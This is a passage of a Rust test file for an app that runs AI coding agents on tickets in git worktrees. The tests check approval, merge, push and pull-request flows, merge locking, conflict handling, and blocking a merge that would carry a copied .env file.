    h.wait_sent(&wt, &format!("Les tests (`{FAILING_TESTS}`) échouent :"))
        .await;
    assert_ne!(h.ticket(&t.id).column, Column::Done);
    // Only new work left in the worktree, not committed: the same.
    let h = harness("tk-already-in-dirty");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = FAILING_TESTS.into();
    });
    let (t, wt) = behind_squashed(&h, &p.id, &r).await;
    std::fs::write(wt.join("neuf.txt"), "neuf\n").unwrap();
    h.core.ticket_approve(&t.id).await.unwrap();
    h.wait_sent(&wt, &format!("Les tests (`{FAILING_TESTS}`) échouent :"))
        .await;
    assert_ne!(h.ticket(&t.id).column, Column::Done);
}

#[tokio::test]
async fn a_ticket_behind_its_target_with_a_line_of_its_own_in_conflict_goes_to_its_conflict() {
    let h = harness("tk-already-in-conflict");
    let (p, r) = h.project(false).await;
    let (t, wt) = behind_squashed(&h, &p.id, &r).await;
    // Its CHANGELOG line written again since the squash: the target does not have it.
    std::fs::write(
        wt.join("CHANGELOG.md"),
        "# CL\n\n## Non publié\n\n- X bis\n- a\n",
    )
    .unwrap();
    commit_all(&wt, "ligne réécrite");
    let head = git(&r, &["rev-parse", "main"]);
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_ne!(t.column, Column::Done);
    assert_ne!(t.outcome.as_deref(), Some("✓ Déjà dans main"));
    assert!(t.conflict || t.blocked.is_some(), "{t:?}");
    assert_eq!(git(&r, &["rev-parse", "main"]), head);
}

#[tokio::test]
async fn a_merged_ticket_keeps_the_commit_its_merge_made_on_the_target() {
    for strategy in ["merge", "squash", "rebase"] {
        let h = harness(&format!("tk-outcome-commit-{strategy}"));
        let (p, r) = h.project(false).await;
        h.set_board(&p.id, |s| s.strategy = strategy.into());
        let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
        // The target moved on meanwhile, so each strategy has a commit of its own to make.
        commit_change(&r, "const a = 2;\n", "main avance");
        let before = git(&r, &["rev-parse", "main"]);
        h.core.ticket_approve(&t.id).await.unwrap();
        let t = h.ticket(&t.id);
        assert_eq!(t.column, Column::Done, "{strategy}: {:?}", t.blocked);
        // The target's head: the merge commit, the squash commit, or the last commit rebased.
        let head = git(&r, &["rev-parse", "refs/heads/main"]);
        assert_ne!(head, before, "{strategy}");
        assert_eq!(
            t.outcome_commit.as_deref(),
            Some(head.as_str()),
            "{strategy}"
        );
    }
}

#[tokio::test]
async fn a_ticket_that_was_not_merged_keeps_no_commit() {
    // Kept, pushed, proposed (without gh: finished in the browser), and nothing to merge.
    for (case, action) in [
        ("keep", "keep"),
        ("push", "push"),
        ("pr", "pr"),
        ("nothing", "merge"),
    ] {
        let h = harness(&format!("tk-outcome-no-commit-{case}"));
        let (p, r) = h.project(false).await;
        github_remote(&h, &r);
        *h.core.gh.write() = None;
        h.set_board(&p.id, |s| s.action = action.into());
        let title = if case == "nothing" {
            "Rien à changer [ok] [rien]"
        } else {
            "Fichier [ok]"
        };
        let (t, _) = reviewed(&h, &p.id, title).await;
        h.core.ticket_approve(&t.id).await.unwrap();
        let t = h.ticket(&t.id);
        assert_eq!(t.column, Column::Done, "{case}: {:?}", t.blocked);
        assert!(t.outcome.is_some(), "{case}");
        assert_eq!(t.outcome_commit, None, "{case}");
    }
}

#[tokio::test]
async fn a_second_validation_while_one_runs_is_refused() {
    let h = harness("tk-double");
    let (p, r) = h.project(false).await;
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    let (a, b) = tokio::join!(h.core.ticket_approve(&t.id), h.core.ticket_approve(&t.id));
    assert!(a.is_ok() != b.is_ok(), "{a:?} {b:?}");
    assert_eq!(h.ticket(&t.id).column, Column::Done);
    assert_eq!(git(&r, &["rev-list", "--count", "HEAD"]), "2");
    // Done: no third one either.
    assert!(h.core.ticket_approve(&t.id).await.is_err());
}

#[tokio::test]
async fn an_approval_not_waited_for_is_refused_as_the_windows_then_runs_in_the_background() {
    let h = harness("tk-approve-detached");
    let (p, r) = h.project(false).await;
    let go = h.dir.join("go");
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = gated_tests(&go, 0);
    });
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    let works = || h.core.works.load(Ordering::Acquire);
    assert_eq!(works(), 0);
    // Refused at once, as the window's, with nothing started: no work counted either.
    let e = h.core.ticket_approve_detached("absent").unwrap_err();
    assert_eq!(format!("{e:#}"), "ticket introuvable");
    assert_eq!(works(), 0);
    h.core
        .edit_ticket(&t.id, |x| {
            x.column = Column::Doing;
            Ok(())
        })
        .unwrap();
    let e = h.core.ticket_approve_detached(&t.id).unwrap_err();
    assert_eq!(format!("{e:#}"), "Ce ticket n'est pas à tester.");
    assert_eq!(works(), 0);
    h.core
        .edit_ticket(&t.id, |x| {
            x.column = Column::Review;
            Ok(())
        })
        .unwrap();
    assert_eq!(h.ticket(&t.id).step, None);
    // It answers while the tests still run: the approval is under way, its end is not waited for.
    h.core.ticket_approve_detached(&t.id).unwrap();
    // Counted from the moment the approval is held, not from when its task begins: the app does not
    // restart for an update in between.
    assert!(works() > 0);
    assert_eq!(h.ticket(&t.id).column, Column::Review);
    assert!(h.ticket(&t.id).step.is_some());
    h.wait_ticket(&t.id, "tests running", |t| {
        t.step.as_deref() == Some("Tests…")
    })
    .await;
    // The app does not restart for an update meanwhile, and a second approval refused leaves the
    // count as it is.
    let counted = works();
    assert!(counted > 0);
    let e = h.core.ticket_approve_detached(&t.id).unwrap_err();
    assert_eq!(
        format!("{e:#}"),
        "La validation de ce ticket est déjà en cours."
    );
    assert_eq!(works(), counted);
    // The tests pass: it goes on to the end by itself, as an approval awaited does.
    std::fs::write(&go, "").unwrap();
    h.wait_ticket(&t.id, "done", |t| t.column == Column::Done)
        .await;
    let done = h.ticket(&t.id);
    assert_eq!(done.outcome.as_deref(), Some("⤵ Mergé dans main · squash"));
    assert_eq!(git(&r, &["rev-list", "--count", "HEAD"]), "2");
    h.wait("the work to be over", |h| {
        h.core.works.load(Ordering::Acquire) == 0
    })
    .await;
}

#[tokio::test]
async fn an_approval_not_waited_for_that_fails_blocks_the_ticket_and_tells_the_user() {
    let h = harness("tk-approve-detached-fails");
    let (p, r) = h.project(false).await;
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    // The project's folder has changes of its own on the target: the merge is refused.
    std::fs::write(r.join("src").join("app.ts"), "const a = 99; // en cours\n").unwrap();
    h.core.ticket_approve_detached(&t.id).unwrap();
    let reason = "Le dossier du projet a des modifications non commitées sur main";
    h.wait_ticket(&t.id, "blocked", |t| t.blocked.is_some())
        .await;
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.step.as_deref(), t.blocked.as_deref()),
        (Column::Review, None, Some(reason))
    );
    h.wait("the alert", |h| {
        h.alerts()
            .iter()
            .any(|a| a.ends_with(&format!("DEM-1 bloqué : {reason}")))
    })
    .await;
}

#[tokio::test]
async fn a_ticket_is_not_validated_while_its_agent_works() {
    let h = harness("tk-approve-busy");
    let (p, r) = h.project(false).await;
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    let aid = t.agent_id.clone().unwrap();
    h.core
        .send_message(&aid, "Encore un détail [lent]".into(), vec![])
        .await
        .unwrap();
    h.wait("its turn running", |h| {
        h.agent(&aid).status == AgentStatus::Running
    })
    .await;
    let e = h.core.ticket_approve(&t.id).await.unwrap_err();
    assert_eq!(
        format!("{e:#}"),
        "L'agent de ce ticket travaille encore : attends la fin de son tour pour valider."
    );
    let still = h.ticket(&t.id);
    assert_eq!(
        (still.column, still.step, still.blocked),
        (Column::Review, None, None)
    );
    assert_eq!(git(&r, &["rev-list", "--count", "HEAD"]), "1");
    // Its turn over, the validation goes.
    h.core.interrupt(&aid).await.unwrap();
    h.wait("its turn over", |h| !h.agent(&aid).status.is_active())
        .await;
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(
        h.ticket(&t.id).column,
        Column::Done,
        "{:?}",
        h.ticket(&t.id).blocked
    );
}

#[tokio::test]
async fn an_agent_that_cannot_be_archived_leaves_its_ticket_done() {
    let h = harness("tk-archive-fails");
    let (p, r) = h.project(false).await;
    // The tests wait for the go of this test; meanwhile the agent goes from under the validation.
    let go = h.dir.join("go");
    let cmd = format!(
        "node -e \"const t = setInterval(() => {{ if (require('fs').existsSync('{}')) clearInterval(t); }}, 20)\"",
        go.to_string_lossy().replace('\\', "/")
    );
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = cmd;
    });
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    let aid = t.agent_id.clone().unwrap();
    let meanwhile = async {
        h.wait_ticket(&t.id, "tests running", |t| {
            t.step.as_deref() == Some("Tests…")
        })
        .await;
        // Deleted (its process killed) without its ticket knowing: archiving it fails.
        let gone = h.core.agents.write().remove(&aid).unwrap();
        if let Some(p) = gone.lock().proc.take() {
            p.kill();
        }
        std::fs::write(&go, "").unwrap();
    };
    let (approved, ()) = tokio::join!(h.core.ticket_approve(&t.id), meanwhile);
    approved.unwrap();
    // Merged: the ticket is done all the same, not blocked by what came after.
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.step.as_deref(), t.blocked.as_deref()),
        (Column::Done, None, None)
    );
    assert_eq!(t.outcome.as_deref(), Some("⤵ Mergé dans main · squash"));
    assert_eq!(git(&r, &["rev-list", "--count", "HEAD"]), "2");
    assert_eq!(h.alerts(), ["demo | DEM-1 prêt à tester"]);
    // Nor does it keep the merged worktree and branch.
    assert!(!wt.exists() && !has_branch(&r, "ticket/dem-1"));
}

#[tokio::test]
async fn archiving_its_agent_during_the_validation_stops_it_before_anything_is_merged() {
    let h = harness("tk-approve-archived");
    let (p, r) = h.project(false).await;
    let go = h.dir.join("go");
    let cmd = format!(
        "node -e \"const t = setInterval(() => {{ if (require('fs').existsSync('{}')) clearInterval(t); }}, 20)\"",
        go.to_string_lossy().replace('\\', "/")
    );
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = cmd;
    });
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let aid = t.agent_id.clone().unwrap();
    let meanwhile = async {
        h.wait_ticket(&t.id, "tests running", |t| {
            t.step.as_deref() == Some("Tests…")
        })
        .await;
        h.core.archive_agent(&aid, true).await.unwrap();
        std::fs::write(&go, "").unwrap();
    };
    let (approved, ()) = tokio::join!(h.core.ticket_approve(&t.id), meanwhile);
    approved.unwrap();
    // Back to do with its agent gone, as an archive does; nothing went on after it.
    let t = h.ticket(&t.id);
    assert_eq!(
        (
            t.column,
            t.step.as_deref(),
            t.blocked.as_deref(),
            t.agent_id
        ),
        (Column::Todo, None, None, None)
    );
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "1");
    assert_eq!(git(&wt, &["status", "--porcelain"]), "?? dem-1.txt");
    assert_eq!(h.alerts(), ["demo | DEM-1 prêt à tester"]);
}

#[tokio::test]
async fn validating_left_as_is_keeps_the_agent_and_its_changes() {
    let h = harness("tk-keep");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.action = "keep".into());
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    // Its worktree holds a file not committed: kept, and said (ESC-143).
    assert_eq!(
        (t.column, t.outcome.as_deref()),
        (
            Column::Done,
            Some("◇ Laissé dans le worktree · worktree gardé : 1 fichier(s) non commité(s)")
        )
    );
    assert!(!h.agent(t.agent_id.as_deref().unwrap()).archived);
    assert_eq!(git(&wt, &["status", "--porcelain"]), "?? dem-1.txt");
}

/// A test command that waits for the file `go`, then ends with `code`.
pub(crate) fn gated_tests(go: &Path, code: u8) -> String {
    format!(
        "node -e \"const t = setInterval(() => {{ if (require('fs').existsSync('{}')) {{ clearInterval(t); process.exitCode = {code}; }} }}, 20)\"",
        go.to_string_lossy().replace('\\', "/")
    )
}

#[tokio::test]
async fn failing_tests_of_a_ticket_whose_agent_was_archived_meanwhile_leave_it_alone() {
    let h = harness("tk-tests-fail-archived");
    let (p, _) = h.project(false).await;
    let go = h.dir.join("go");
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = gated_tests(&go, 1);
    });
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    let a = t.agent_id.clone().unwrap();
    let launches = h.launches(&wt).len();
    let meanwhile = async {
        h.wait_ticket(&t.id, "tests running", |t| {
            t.step.as_deref() == Some("Tests…")
        })
        .await;
        // Archived: the ticket goes back to do, and starts again with another agent.
        h.core.archive_agent(&a, true).await.unwrap();
        h.wait_ticket(&t.id, "to test with another agent", |x| {
            x.column == Column::Review && x.agent_id.as_deref().is_some_and(|b| b != a)
        })
        .await;
        std::fs::write(&go, "").unwrap();
    };
    let (approved, ()) = tokio::join!(h.core.ticket_approve(&t.id), meanwhile);
    approved.unwrap();
    // The ticket is the new agent's, as it was.
    let after = h.ticket(&t.id);
    assert_ne!(after.agent_id.as_deref(), Some(a.as_str()));
    assert_eq!(
        (
            after.column,
            after.iteration,
            after.step.as_deref(),
            after.blocked.as_deref()
        ),
        (Column::Review, 1, None, None)
    );
    // The archived agent was neither told about the tests nor started again.
    assert!(h.agent(&a).archived);
    assert_eq!(h.launches(&wt).len(), launches);
    assert!(
        !h.stdin_messages(&wt).iter().any(|m| m["message"]["content"]
            .as_str()
            .unwrap_or_default()
            .starts_with("Les tests"))
    );
}

#[tokio::test]
async fn a_copied_file_committed_then_removed_still_stops_the_merge() {
    let h = harness("tk-env-history");
    let (p, r) = h.project(false).await;
    ignore(&r, ".env");
    std::fs::write(r.join(".env"), "SECRET=1\n").unwrap();
    h.set_board(&p.id, |s| s.strategy = "merge".into());
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok] [commite] [retire-env]").await;
    // Gone from the branch's files, still in its history (which a merge commit would bring).
    assert_eq!(
        git(&wt, &["diff", "--name-only", "main...HEAD"]),
        "dem-1.txt"
    );
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    // Told apart from one still in the branch: what is to fix is its history.
    assert_eq!(
        (t.column, t.blocked.as_deref()),
        (
            Column::Review,
            Some(".env copié du projet est dans l'historique de la branche")
        )
    );
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "1");
}

#[tokio::test]
async fn a_copied_file_a_merge_commit_of_the_agent_brought_stops_the_merge() {
    let h = harness("tk-env-merge");
    let (p, r) = h.project(false).await;
    ignore(&r, ".env");
    std::fs::write(r.join(".env"), "SECRET=1\n").unwrap();
    git(&r, &["branch", "release"]);
    h.set_board(&p.id, |s| s.target = "release".into());
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    // The target moved on; the agent merged it into its branch and, resolving with
    // `git add -A` and forcing what git ignores, committed the copied .env with the merge.
    commit_change(&r, "const a = 3;\n", "main change");
    git(&r, &["branch", "-f", "release", "main"]);
    git(&wt, &["merge", "-q", "--no-ff", "--no-commit", "release"]);
    git(&wt, &["add", "-A"]);
    git(&wt, &["add", "-f", ".env"]);
    git(&wt, &["commit", "-qm", "merge release"]);
    assert!(git(&wt, &["ls-tree", "-r", "--name-only", "HEAD"]).contains(".env"));
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.blocked.as_deref()),
        (
            Column::Review,
            Some(".env copié du projet est commité dans la branche")
        )
    );
    assert_eq!(
        git(&r, &["ls-tree", "-r", "--name-only", "release"]),
        "src/app.ts"
    );
}

#[tokio::test]
async fn the_merge_lock_of_a_repository_is_one_however_its_path_is_spelled() {
    use crate::tickets::merge_lock_key;
    let h = harness("tk-lock-key");
    let (_, r) = h.project(false).await;
    let a = r.to_string_lossy().to_string();
    let b = if cfg!(windows) {
        a.replace('\\', "/").to_uppercase()
    } else {
        format!("{a}/")
    };
    assert_eq!(merge_lock_key(&a), merge_lock_key(&b));
    assert!(std::sync::Arc::ptr_eq(
        &h.core.merge_lock(&a),
        &h.core.merge_lock(&b)
    ));
    assert_ne!(
        merge_lock_key(&a),
        merge_lock_key(&h.dir.join("data").to_string_lossy())
    );
    // A folder that is not there: compared as it is written, case and separators aside.
    assert_eq!(
        merge_lock_key("C:\\Nulle\\Part\\"),
        merge_lock_key("c:/nulle/part")
    );
}

#[tokio::test]
async fn archiving_its_agent_while_its_merge_waits_merges_nothing() {
    let h = harness("tk-lock-archive");
    let (p, r) = h.project(false).await;
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let aid = t.agent_id.clone().unwrap();
    // Another validation merges into this repository: this one waits for it.
    let repo = h.core.toplevel(&p.path).await.unwrap();
    let lock = h.core.merge_lock(&repo);
    let held = lock.lock().await;
    let meanwhile = async {
        h.wait_ticket(&t.id, "at the merge", |t| {
            t.step.as_deref() == Some("Merge…")
        })
        .await;
        h.core.archive_agent(&aid, true).await.unwrap();
        drop(held);
    };
    let (approved, ()) = tokio::join!(h.core.ticket_approve(&t.id), meanwhile);
    approved.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.step.as_deref(), t.blocked.as_deref()),
        (Column::Todo, None, None)
    );
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "1");
}

#[tokio::test]
async fn a_merge_leftover_of_another_ticket_does_not_hold_the_target() {
    let h = harness("tk-merge-leftover");
    let (p, r) = h.project(false).await;
    git(&r, &["branch", "release"]);
    h.set_board(&p.id, |s| s.target = "release".into());
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    // Left, registered, by the cut validation of another ticket.
    let stale = r.join(".claude").join("worktrees").join(".merge-dem-9");
    git(
        &r,
        &["worktree", "add", "-q", &stale.to_string_lossy(), "release"],
    );
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(
        h.ticket(&t.id).outcome.as_deref(),
        Some("⤵ Mergé dans release · squash"),
        "{:?}",
        h.ticket(&t.id).blocked
    );
    assert_eq!(git(&r, &["show", "release:dem-1.txt"]), "Boucle 1");
    assert!(!stale.exists());
    assert!(!git(&r, &["worktree", "list"]).contains(".merge-"));
}

#[tokio::test]
async fn a_worktree_no_longer_on_its_branch_is_not_committed() {
    let h = harness("tk-worktree-detached");
    let (p, r) = h.project(false).await;
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    git(&wt, &["checkout", "-q", "--detach"]);
    let tip = git(&r, &["rev-parse", "ticket/dem-1"]);
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.blocked.as_deref()),
        (
            Column::Review,
            Some("Le worktree n'est plus sur la branche ticket/dem-1")
        )
    );
    assert_eq!(git(&r, &["rev-parse", "ticket/dem-1"]), tip);
    assert_eq!(git(&wt, &["status", "--porcelain"]), "?? dem-1.txt");
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "1");
}

#[tokio::test]
async fn validations_into_the_same_folder_merge_one_at_a_time() {
    let h = harness("tk-merge-lock");
    let (p, r) = h.project(false).await;
    let (a, _) = reviewed(&h, &p.id, "Un [ok]").await;
    let (b, _) = reviewed(&h, &p.id, "Deux [ok]").await;
    let (c, _) = reviewed(&h, &p.id, "Trois [ok]").await;
    // A merge into this repository under way: the validation waits for it.
    let repo = h.core.toplevel(&p.path).await.unwrap();
    let lock = h.core.merge_lock(&repo);
    let held = lock.lock().await;
    let waits = async {
        h.wait_ticket(&a.id, "at the merge", |t| {
            t.step.as_deref() == Some("Merge…")
        })
        .await;
        for _ in 0..25 {
            tokio::time::sleep(Duration::from_millis(20)).await;
            assert_eq!(h.ticket(&a.id).step.as_deref(), Some("Merge…"));
        }
        assert_eq!(git(&r, &["rev-list", "--count", "main"]), "1");
        drop(held);
    };
    let (approved, ()) = tokio::join!(h.core.ticket_approve(&a.id), waits);
    approved.unwrap();
    assert_eq!(h.ticket(&a.id).column, Column::Done);
    // Two at once: one after the other, both merged.
    let (x, y) = tokio::join!(h.core.ticket_approve(&b.id), h.core.ticket_approve(&c.id));
    x.unwrap();
    y.unwrap();
    for id in [&b.id, &c.id] {
        assert_eq!(
            h.ticket(id).column,
            Column::Done,
            "{:?}",
            h.ticket(id).blocked
        );
    }
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "4");
    assert_eq!(git(&r, &["status", "--porcelain"]), "");
    assert!(["dem-1.txt", "dem-2.txt", "dem-3.txt"]
        .iter()
        .all(|f| r.join(f).exists()));
}

#[tokio::test]
async fn a_haiku_that_never_reads_its_question_does_not_hold_up_the_validation() {
    let h = harness("tk-haiku-stalled");
    // More than a pipe holds: writing it waits for a reader that never comes.
    let prompt = "x".repeat(5 * 1024 * 1024);
    let started = std::time::Instant::now();
    let answer = tokio::time::timeout(
        Duration::from_secs(20),
        h.core
            .one_shot_within("[sourd]", &prompt, Duration::from_secs(2), None, None),
    )
    .await
    .expect("the question to Haiku was never given up");
    assert!(answer.is_err());
    assert!(started.elapsed() < Duration::from_secs(10));
}

#[tokio::test]
async fn a_message_sent_during_the_tests_stops_the_validation_before_its_commit() {
    let h = harness("tk-busy-after-tests");
    let (p, r) = h.project(false).await;
    let go = h.dir.join("go");
    h.set_board(&p.id, |s| {
        s.tests_first = true;
        s.test_command = gated_tests(&go, 0);
    });
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    let aid = t.agent_id.clone().unwrap();
    let tip = git(&r, &["rev-parse", "ticket/dem-1"]);
    let meanwhile = async {
        h.wait_ticket(&t.id, "tests running", |t| {
            t.step.as_deref() == Some("Tests…")
        })
        .await;
        h.core
            .send_message(&aid, "Encore un détail [lent]".into(), vec![])
            .await
            .unwrap();
        h.wait("its turn running", |h| {
            h.agent(&aid).status == AgentStatus::Running
        })
        .await;
        std::fs::write(&go, "").unwrap();
    };
    let (approved, ()) = tokio::join!(h.core.ticket_approve(&t.id), meanwhile);
    approved.unwrap();
    let blocked = h.ticket(&t.id);
    assert_eq!(
        (
            blocked.column,
            blocked.step.as_deref(),
            blocked.blocked.as_deref()
        ),
        (
            Column::Review,
            None,
            Some(
                "L'agent de ce ticket travaille encore : attends la fin de son tour pour valider."
            )
        )
    );
    // Nothing of its work in progress committed.
    assert_eq!(git(&r, &["rev-parse", "ticket/dem-1"]), tip);
    assert_eq!(git(&wt, &["status", "--porcelain"]), "?? dem-1.txt");
    // Its turn over, "Réessayer" goes through.
    h.core.interrupt(&aid).await.unwrap();
    h.wait("its turn over", |h| !h.agent(&aid).status.is_active())
        .await;
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(
        h.ticket(&t.id).column,
        Column::Done,
        "{:?}",
        h.ticket(&t.id).blocked
    );
}

#[tokio::test]
async fn a_rebase_conflict_leaves_the_tickets_branch_as_it_was() {
    let h = harness("tk-rebase-conflict");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.strategy = "rebase".into());
    // Its agent committed all its work, a change of src/app.ts included.
    let (t, wt) = reviewed(&h, &p.id, "Conflit [ok] [commite]").await;
    std::fs::write(wt.join("src").join("app.ts"), "const a = 2;\n").unwrap();
    git(&wt, &["commit", "-qam", "agent"]);
    commit_change(&r, "const a = 3;\n", "main change");
    let tip = git(&r, &["rev-parse", "ticket/dem-1"]);
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(t.column, Column::Review);
    assert!(
        t.blocked
            .as_deref()
            .is_some_and(|b| b.starts_with("Conflit avec main")),
        "{:?}",
        t.blocked
    );
    // The rebase undone: the branch, its worktree and the target as they were.
    assert_eq!(git(&r, &["rev-parse", "ticket/dem-1"]), tip);
    assert_eq!(
        git(&wt, &["rev-parse", "--abbrev-ref", "HEAD"]),
        "ticket/dem-1"
    );
    assert_eq!(git(&wt, &["status", "--porcelain"]), "");
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "2");
}

#[tokio::test]
async fn a_merge_conflict_in_the_project_folder_leaves_the_users_untracked_files() {
    let h = harness("tk-merge-conflict");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.strategy = "merge".into());
    let (t, wt) = reviewed(&h, &p.id, "Conflit [ok]").await;
    std::fs::write(wt.join("src").join("app.ts"), "const a = 2;\n").unwrap();
    commit_change(&r, "const a = 3;\n", "main change");
    // The user's own files, never in git.
    std::fs::write(r.join("notes.txt"), "à garder\n").unwrap();
    std::fs::write(r.join("src").join("brouillon.ts"), "// à garder\n").unwrap();
    let head = git(&r, &["rev-parse", "HEAD"]);
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(t.column, Column::Review);
    assert!(
        t.blocked
            .as_deref()
            .is_some_and(|b| b.starts_with("Conflit avec main")),
        "{:?}",
        t.blocked
    );
    assert_eq!(git(&r, &["rev-parse", "HEAD"]), head);
    assert_eq!(
        git(&r, &["status", "--porcelain"]),
        "?? notes.txt\n?? src/brouillon.ts"
    );
    assert_eq!(
        std::fs::read_to_string(r.join("notes.txt")).unwrap(),
        "à garder\n"
    );
    assert_eq!(
        std::fs::read_to_string(r.join("src").join("app.ts")).unwrap(),
        "const a = 3;\n"
    );
}

// ---------- pull requests, pushes, conflicts, rejection ----------

/// The project's repository gets a remote that reads as GitHub's but is a local bare repository
/// (a git `insteadOf` rule): pushes work, without network.
pub(crate) fn github_remote(h: &Harness, r: &Path) -> PathBuf {
    let bare = h.dir.join("remote.git");
    git(
        &h.dir,
        &[
            "init",
            "-q",
            "--bare",
            "-b",
            "main",
            &bare.to_string_lossy(),
        ],
    );
    let url = "https://github.com/acme/demo.git";
    git(r, &["remote", "add", "origin", url]);
    let rule = format!(
        "url.{}.insteadOf",
        bare.to_string_lossy().replace('\\', "/")
    );
    git(r, &["config", &rule, url]);
    git(r, &["push", "-qu", "origin", "main"]);
    bare
}

fn fake_gh() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("tests")
        .join("fixtures")
        .join(if cfg!(windows) {
            "fake-gh.cmd"
        } else {
            "fake-gh"
        })
}

/// The calls of the fake `gh` run in `cwd` (an earlier run's log of the same folder is gone with
/// `test_dir`).
fn gh_calls(cwd: &Path) -> Vec<Value> {
    let key: String = cwd
        .to_string_lossy()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() { c } else { '_' })
        .collect();
    std::fs::read_to_string(std::env::temp_dir().join(format!("fake-gh-{key}.jsonl")))
        .unwrap_or_default()
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect()
}

/// The branches of a (bare) repository.
fn branches_of(repo: &Path) -> String {
    git(
        repo,
        &["for-each-ref", "--format=%(refname:short)", "refs/heads"],
    )
}

#[tokio::test]
async fn validating_by_push_publishes_the_tickets_branch_and_archives_its_agent() {
    let h = harness("tk-push");
    let (p, r) = h.project(false).await;
    let bare = github_remote(&h, &r);
    h.set_board(&p.id, |s| s.action = "push".into());
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        t.outcome.as_deref(),
        Some("⇡ Poussé sur ticket/dem-1"),
        "{:?}",
        t.blocked
    );
    assert_eq!(t.column, Column::Done);
    assert_eq!(git(&bare, &["show", "ticket/dem-1:dem-1.txt"]), "Boucle 1");
    // Committed with the generated message, and tracking its remote branch.
    assert_eq!(
        git(&bare, &["log", "-1", "--format=%s", "ticket/dem-1"]),
        "feat: travail du faux claude [DEM-1]"
    );
    assert_eq!(
        git(
            &r,
            &["rev-parse", "--abbrev-ref", "ticket/dem-1@{upstream}"]
        ),
        "origin/ticket/dem-1"
    );
    assert!(h.agent(t.agent_id.as_deref().unwrap()).archived);
    // Its worktree goes, its branch (pushed) stays; the target is untouched.
    assert!(!wt.exists() && has_branch(&r, "ticket/dem-1"));
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "1");
    // Without the cleanup, the worktree stays too.
    h.set_board(&p.id, |s| s.cleanup = false);
    let (u, wt) = reviewed(&h, &p.id, "Autre fichier [ok]").await;
    h.core.ticket_approve(&u.id).await.unwrap();
    assert_eq!(h.ticket(&u.id).column, Column::Done);
    assert!(wt.is_dir() && has_branch(&r, "ticket/dem-2"));
}

#[tokio::test]
async fn without_gh_a_github_pull_request_is_finished_in_the_browser() {
    let h = harness("tk-pr-compare");
    let (p, r) = h.project(false).await;
    let bare = github_remote(&h, &r);
    *h.core.gh.write() = None;
    h.set_board(&p.id, |s| s.action = "pr".into());
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        t.outcome.as_deref(),
        Some("⇡ ticket/dem-1 poussée · PR à finaliser"),
        "{:?}",
        t.blocked
    );
    let url = t.outcome_url.unwrap();
    assert!(
        url.starts_with("https://github.com/acme/demo/compare/main...ticket/dem-1?expand=1&title=feat%3A%20travail%20du%20faux%20claude%20%5BDEM-1%5D&body="),
        "{url}"
    );
    assert!(h
        .events
        .lock()
        .iter()
        .any(|e| e["type"] == "openUrl" && e["url"] == url.as_str()));
    assert_eq!(git(&bare, &["show", "ticket/dem-1:dem-1.txt"]), "Boucle 1");
    assert!(h.agent(t.agent_id.as_deref().unwrap()).archived);
    // Its worktree goes, its branch (pushed, proposed) stays.
    assert!(!wt.exists() && has_branch(&r, "ticket/dem-1"));
}

/// A board on github.com/acme/demo with the GitHub account connected on a fake server that opens
/// pull request #12 (ESC-59: no `gh` any more).
async fn github_board(
    h: &Harness,
    server: &crate::integrations::fake::FakeServer,
) -> (Project, PathBuf) {
